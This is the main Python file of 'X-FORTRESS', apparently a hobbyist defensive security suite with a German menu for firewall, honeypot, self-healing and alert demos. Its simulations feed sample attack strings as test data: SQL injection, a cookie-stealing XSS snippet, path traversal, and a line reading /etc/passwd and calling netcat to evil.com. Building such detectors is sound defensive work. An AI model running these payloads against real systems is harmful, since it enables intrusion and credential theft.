# main.py - X-FORTRESS Phase 4
# Powered by XsiKOM DIGITAL PROJECTS

import json
import sys
import time
from pathlib import Path
from datetime import datetime

from core.dna_code_generator       import DNACodeGenerator
from core.quantum_encryption       import QuantumEncryption
from core.neural_firewall          import NeuralFirewall, NetworkEvent
from core.hacker_tracker           import HackerTracker
from core.bunker_shield            import BunkerShield
from core.stealth_engine           import StealthEngine
from core.advanced_stealth         import AdvancedStealth
from core.intelligent_decoy_engine import IntelligentDecoyEngine
from core.self_healing             import SelfHealingEngine
from core.notification_system      import NotificationSystem

BANNER = """
X-FORTRESS - Phase 4
Self-Healing + Notification System
Powered by XsiKOM DIGITAL PROJECTS
"""

MENU = """
  X-FORTRESS PHASE 4 - HAUPTMENUE
  XsiKOM DIGITAL PROJECTS
  --------------------------------
  [1]  System Status
  [2]  Firewall + Stealth Demo
  [3]  Bunker Shield Demo
  [4]  Self-Healing Demo
  [5]  Notification Demo
  [6]  Vollstaendige Simulation
  [7]  Alle Tests
  [8]  Beenden
  --------------------------------
  Deine Wahl: """


class XFortressPhase4:

    def __init__(self):
        print(BANNER)
        self.config = self._load_config()
        print("INITIALISIERUNG PHASE 4...")
        print()

        # Phase 1
        self.dna        = DNACodeGenerator()
        print()
        self.encryption = QuantumEncryption(
            master_seed=self.dna.get_identity()
        )
        print()

        # Phase 2
        self.firewall = NeuralFirewall()
        print()
        self.tracker  = HackerTracker()
        print()

        # Phase 3
        self.bunker  = BunkerShield()
        print()
        self.stealth = StealthEngine()
        print()
        self.advanced = AdvancedStealth(
            dna_signature=self.dna.get_identity(),
            encryption=self.encryption,
        )
        print()
        self.decoy = IntelligentDecoyEngine()
        print()

        # Phase 4
        self.healer = SelfHealingEngine()
        self._register_components()
        print()

        self.notifier = NotificationSystem(self.config)
        print()

        print("=" * 60)
        print("X-FORTRESS PHASE 4 BEREIT!")
        print("DNA:          " + self.dna.get_identity())
        print("Self-Healing: AKTIV")
        print("Notifications:KONFIGURIERT")
        print("Powered:      XsiKOM DIGITAL PROJECTS")
        print("=" * 60)
        print()

    def _load_config(self):
        p = Path("fortress_config.json")
        if not p.exists():
            print("FEHLER: fortress_config.json fehlt!")
            sys.exit(1)
        with open(p, encoding="utf-8") as f:
            return json.load(f)

    def _register_components(self):
        """Registriert alle Komponenten im Self-Healing"""
        self.healer.register_all({
            "dna":      {"id": self.dna.get_identity(), "layers": 7},
            "firewall": {"patterns": len(self.firewall.attack_patterns), "active": True},
            "tracker":  {"tools": len(self.tracker.tool_signatures), "active": True},
            "bunker":   {"layers": 7, "lockdown": False},
            "stealth":  {"mode": "maximum", "active": True},
            "advanced": {"decoys": len(self.advanced.decoys), "active": True},
            "decoy":    {"active": True},
        })
        self.healer.take_snapshot()

    def _process(self, ip, path, payload, port=80):
        """Verarbeitet einen Request komplett durch Phase 4"""
        # Bunker
        bunker_req = {
            "source_ip": ip,
            "path":      path,
            "payload":   payload,
            "port":      port,
            "size":      len(payload),
        }
        bunker_result = self.bunker.incoming_request(bunker_req)

        # Firewall
        event = NetworkEvent(
            source_ip=ip, destination_ip="10.0.0.1",
            port=port, protocol="HTTP",
            payload=payload, path=path,
            size_bytes=len(payload)
        )
        assessment = self.firewall.analyze_event(event)

        # Tracker
        dossier = self.tracker.track_attack(
            ip, assessment.attack_type.value,
            payload, assessment.confidence,
            assessment.patterns_matched
        )
        dossier_dict = self.tracker.get_dossier(dossier.hacker_id) or {}

        # Stealth
        if assessment.threat_level.name in ("SAFE", "LOW"):
            stealth_resp = self.advanced.zero_delay(
                {"path": path}, assessment.threat_level.name
            )
        else:
            stealth_resp = self.advanced.ai_deception(
                dossier_dict, {"path": path}
            )

        # No-Trace Log
        self.advanced.log_silent({
            "threat": assessment.threat_level.name,
            "path":   path,
            "ip":     ip,
        }, dossier.hacker_id)

        # Notification
        if assessment.threat_level.name in ("CRITICAL", "FORTRESS_BREACH"):
            self.notifier.send_alert(
                assessment.threat_level.name,
                ip,
                assessment.attack_type.value,
                "Path: " + path,
            )

        # Self-Healing Check
        current = {
            "dna":      {"id": self.dna.get_identity(), "layers": 7},
            "firewall": {"patterns": len(self.firewall.attack_patterns), "active": True},
            "bunker":   {"layers": 7, "lockdown": self.bunker.lockdown},
            "stealth":  {"mode": "maximum", "active": True},
            "advanced": {"decoys": len(self.advanced.decoys), "active": True},
            "decoy":    {"active": True},
        }
        heal = self.healer.check(current)

        return {
            "threat":    assessment.threat_level.name,
            "attack":    assessment.attack_type.value,
            "stealth":   stealth_resp,
            "healing":   heal,
            "hacker_id": dossier.hacker_id,
        }

    def run(self):
        while True:
            choice = input(MENU).strip()
            if   choice == "1": self._system_status()
            elif choice == "2": self._firewall_demo()
            elif choice == "3": self._bunker_demo()
            elif choice == "4": self._healing_demo()
            elif choice == "5": self._notification_demo()
            elif choice == "6": self._full_simulation()
            elif choice == "7": self._run_all_tests()
            elif choice == "8":
                print()
                print("X-FORTRESS beendet.")
                print("Powered by XsiKOM DIGITAL PROJECTS")
                print()
                break
            else:
                print("Ungueltige Eingabe!")

    def _system_status(self):
        print()
        print("=" * 60)
        print("X-FORTRESS SYSTEM STATUS - PHASE 4")
        print("Powered by XsiKOM DIGITAL PROJECTS")
        print("Zeit: " + datetime.now().strftime("%Y-%m-%d %H:%M:%S"))
        print("=" * 60)
        print()

        sections = [
            ("DNA",             self.dna.export_dna_card()),
            ("Neural Firewall", self.firewall.get_firewall_status()),
            ("Bunker Shield",   self.bunker.get_status()),
            ("Advanced Stealth",self.advanced.get_status()),
            ("Self-Healing",    self.healer.get_status()),
            ("Notifications",   self.notifier.get_status()),
        ]

        for name, data in sections:
            print("--- " + name + " ---")
            for k, v in list(data.items())[:6]:
                if not isinstance(v, (dict, list)):
                    print("  " + str(k) + ": " + str(v))
            print()

        input("Enter druecken...")

    def _firewall_demo(self):
        print()
        print("=" * 60)
        print("FIREWALL + STEALTH DEMO")
        print("=" * 60)
        print()

        attacks = [
            ("Normal",           "192.168.1.1",    "/api",         "Hello",                 80),
            ("SQL Injection",    "185.143.223.47", "/login",       "OR 1=1 DROP TABLE",     80),
            ("XSS",             "91.214.44.120",  "/comment",     "<script>cookie</script>",80),
            ("Command",         "203.0.113.55",   "/exec",        "cat /etc/passwd",       443),
            ("Dir Traversal",   "178.62.33.91",   "/../etc",      "../../../etc",          80),
        ]

        print("{:<20} {:<17} {:<12} {:<25}".format(
            "Angriff", "IP", "Level", "Hacker sieht"
        ))
        print("-" * 78)

        for name, ip, path, payload, port in attacks:
            r = self._process(ip, path, payload, port)
            visible = str(r["stealth"].get("status", 200)) + " (" + str(r["stealth"].get("delay_ms", 0)) + "ms)"
            print("{:<20} {:<17} {:<12} {}".format(
                name, ip, r["threat"], visible
            ))
            time.sleep(0.1)

        print()
        input("Enter druecken...")

    def _bunker_demo(self):
        print()
        print("=" * 60)
        print("BUNKER SHIELD DEMO")
        print("=" * 60)
        print()

        tests = [
            ("Normal",        {"source_ip": "1.1.1.1", "path": "/public",      "port": 80,  "size": 100}),
            ("Port 22",       {"source_ip": "2.2.2.2", "path": "/data",        "port": 22,  "size": 100}),
            ("Honeypot .env", {"source_ip": "3.3.3.3", "path": "/.env",        "port": 80,  "size": 100}),
            ("Admin Login",   {"source_ip": "4.4.4.4", "path": "/admin/login", "port": 80,  "size": 100}),
            ("Zu gross",      {"source_ip": "5.5.5.5", "path": "/upload",      "port": 80,  "size": 11000000}),
        ]

        for name, req in tests:
            r = self.bunker.incoming_request(req)
            if r["honeypot_triggered"]:
                status = "HONEYPOT"
            elif r["allowed"]:
                status = "ERLAUBT"
            else:
                status = "BLOCKIERT"
            print("{:<15} -> {}".format(name, status))

        print()
        st = self.bunker.get_status()
        print("Bunker Status: " + st["Status"])
        print("Breaches:      " + str(st["Breach-Log"]))
        print()
        input("Enter druecken...")

    def _healing_demo(self):
        print()
        print("=" * 60)
        print("SELF-HEALING DEMO")
        print("Powered by XsiKOM DIGITAL PROJECTS")
        print("=" * 60)
        print()

        print("Normaler Zustand:")
        normal = {
            "dna":      {"id": self.dna.get_identity(), "layers": 7},
            "firewall": {"patterns": len(self.firewall.attack_patterns), "active": True},
            "bunker":   {"layers": 7, "lockdown": False},
            "stealth":  {"mode": "maximum", "active": True},
            "advanced": {"decoys": len(self.advanced.decoys), "active": True},
            "decoy":    {"active": True},
        }
        result = self.healer.check(normal)
        print("  Healthy:  " + str(result["healthy"]))
        print("  Repairs:  " + str(result["repairs_made"]))
        print("  Score:    " + str(self.healer.integrity_score(normal)) + "%")
        print()

        print("Manipulierter Zustand (Simulation):")
        damaged = {
            "dna":      {"id": "MANIPULIERT!", "layers": 0},
            "firewall": {"patterns": 0, "active": False},
            "bunker":   {"layers": 0, "lockdown": True},
            "stealth":  {"mode": "disabled", "active": False},
            "advanced": {"decoys": 0, "active": False},
            "decoy":    {"active": False},
        }
        result2 = self.healer.check(damaged)
        print("  Issues:   " + str(result2["issues_found"]))
        print("  Repairs:  " + str(result2["repairs_made"]))
        print("  Repaired: " + str(result2["repaired"]))
        print()

        print("Nach Reparatur:")
        score = self.healer.integrity_score(normal)
        print("  Score:    " + str(score) + "%")
        print("  Status:   WIEDERHERGESTELLT")
        print()

        log = self.healer.get_repair_history(5)
        if log:
            print("Letzte Reparaturen:")
            for r in log:
                print("  [" + r["time"] + "] " + r["component"] + " -> " + r["action"])

        print()
        input("Enter druecken...")

    def _notification_demo(self):
        print()
        print("=" * 60)
        print("NOTIFICATION SYSTEM DEMO")
        print("Powered by XsiKOM DIGITAL PROJECTS")
        print("=" * 60)
        print()

        alerts = [
            ("CRITICAL",        "185.143.223.47", "sql_injection",     "SQL Injection erkannt"),
            ("FORTRESS_BREACH", "91.214.44.120",  "zero_day",          "Zero-Day Exploit!"),
            ("HIGH",            "203.0.113.55",   "brute_force",       "Brute Force Angriff"),
            ("WARNING",         "178.62.33.91",   "port_scan",         "Port Scan erkannt"),
            ("CRITICAL",        "45.142.212.100", "data_exfiltration", "Daten-Diebstahl Versuch"),
        ]

        print("Sende Alarme...")
        print()

        for level, ip, atype, detail in alerts:
            self.notifier.send_alert(level, ip, atype, detail)
            print("[" + level + "] " + ip + " | " + atype)
            time.sleep(0.2)

        print()
        recent = self.notifier.get_recent_alerts(5)
        print("Letzte " + str(len(recent)) + " Alarme:")
        for a in recent:
            print("  " + a["id"] + " | " + a["level"] + " | " + a["ip"])

        print()
        stats = self.notifier.get_stats()
        print("Statistiken:")
        print("  Gesamt:   " + str(stats["total"]))
        print("  Level:    " + str(stats["by_level"]))

        print()
        input("Enter druecken...")

    def _full_simulation(self):
        print()
        print("=" * 60)
        print("VOLLSTAENDIGE X-FORTRESS SIMULATION")
        print("Alle Phasen aktiv")
        print("Powered by XsiKOM DIGITAL PROJECTS")
        print("=" * 60)
        print()

        scenarios = [
            ("192.168.1.100",  "/api/data",           "Hello World",                        80),
            ("185.143.223.47", "/login",              "OR 1=1 DROP TABLE users",            80),
            ("91.214.44.120",  "/comment",            "<script>document.cookie</script>",   80),
            ("203.0.113.55",   "/exec",               "cat /etc/passwd nc evil.com 4444",  443),
            ("178.62.33.91",   "/.env",               "looking for secrets",                80),
            ("45.142.212.100", "/admin/login",        "admin password brute force",         80),
            ("67.43.156.12",   "/api/users/export",   "SELECT FROM users INTO OUTFILE",    443),
            ("109.86.45.201",  "/wp-admin",           "wordpress exploit",                  80),
        ]

        print("{:<17} {:<15} {:<12} {:<25} {:<10}".format(
            "IP", "Path", "Threat", "Hacker sieht", "Healing"
        ))
        print("-" * 82)

        for ip, path, payload, port in scenarios:
            r = self._process(ip, path, payload, port)
            visible  = str(r["stealth"].get("status", 200)) + " (" + str(r["stealth"].get("delay_ms", 0)) + "ms)"
            healed   = str(r["healing"]["repairs_made"]) + " repairs"
            print("{:<17} {:<15} {:<12} {:<25} {}".format(
                ip, path[:14], r["threat"], visible, healed
            ))
            time.sleep(0.15)

        print()
        print("SIMULATION ABGESCHLOSSEN")
        print()

        print("Self-Healing:  " + str(self.healer.heal_count) + " Reparaturen")
        print("No-Trace Logs: " + str(self.advanced.stats["no_trace_logs"]))
        print("AI Deceptions: " + str(self.advanced.stats["ai_deceptions"]))
        print("Alarme gesamt: " + str(self.notifier.get_stats()["total"]))
        print("Hacker tracked:" + str(len(self.tracker.dossiers)))

        print()
        input("Enter druecken...")

    def _run_all_tests(self):
        print()
        print("Starte alle Tests...")
        print()

        import tests.test_dna          as t1
        import tests.test_encryption   as t2
        import tests.test_firewall     as t3
        import tests.test_tracker      as t4
        import tests.test_bunker       as t5
        import tests.test_healing      as t6
        import tests.test_notification as t7

        results = []
        for name, module in [
            ("DNA",           t1),
            ("Encryption",    t2),
            ("Firewall",      t3),
            ("Tracker",       t4),
            ("Bunker",        t5),
            ("Self-Healing",  t6),
            ("Notification",  t7),
        ]:
            try:
                ok = module.run_all_tests()
                results.append((name, ok))
            except Exception as e:
                print("Fehler in " + name + ": " + str(e))
                results.append((name, False))

        print()
        print("=" * 40)
        print("GESAMT-ERGEBNIS:")
        print()
        for name, ok in results:
            sym = "OK" if ok else "FEHLER"
            print("[" + sym + "] " + name)

        all_ok = all(r[1] for r in results)
        total  = sum(1 for r in results if r[1])
        print()
        print(str(total) + "/" + str(len(results)) + " Module OK")
        print("ALLE TESTS BESTANDEN!" if all_ok else "FEHLER GEFUNDEN!")
        print()
        input("Enter druecken...")


if __name__ == "__main__":
    try:
        XFortressPhase4().run()
    except KeyboardInterrupt:
        print("\nX-FORTRESS unterbrochen.")
        print("Powered by XsiKOM DIGITAL PROJECTS")
    except Exception as e:
        print("\nFehler: " + str(e))
        import traceback
        traceback.print_exc()